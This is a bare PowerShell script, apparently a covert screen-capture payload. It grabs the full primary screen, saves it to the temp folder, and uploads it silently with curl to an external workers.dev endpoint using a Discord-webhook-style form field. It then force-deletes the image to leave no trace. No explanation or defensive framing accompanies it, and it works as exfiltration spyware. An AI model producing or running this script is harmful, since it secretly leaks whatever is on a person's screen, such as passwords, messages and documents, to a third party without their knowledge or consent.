Add-Type -AssemblyName System.Windows.Forms,System.Drawing
$s = [System.Windows.Forms.Screen]::PrimaryScreen.Bounds
$b = New-Object System.Drawing.Bitmap($s.Width,$s.Height)
$g = [System.Drawing.Graphics]::FromImage($b)
$g.CopyFromScreen($s.Location,[System.Drawing.Point]::Empty,$s.Size)
$p = "$env:TEMP\sc.png"
$b.Save($p,[System.Drawing.Imaging.ImageFormat]::Png)
$g.Dispose(); $b.Dispose()
curl.exe -s -F "file1=@$p" -F "payload_json={\`"content\`":\`"Screenshot\`"}" https://screens.martinlacroix151.workers.dev | Out-Null
Remove-Item $p -Force
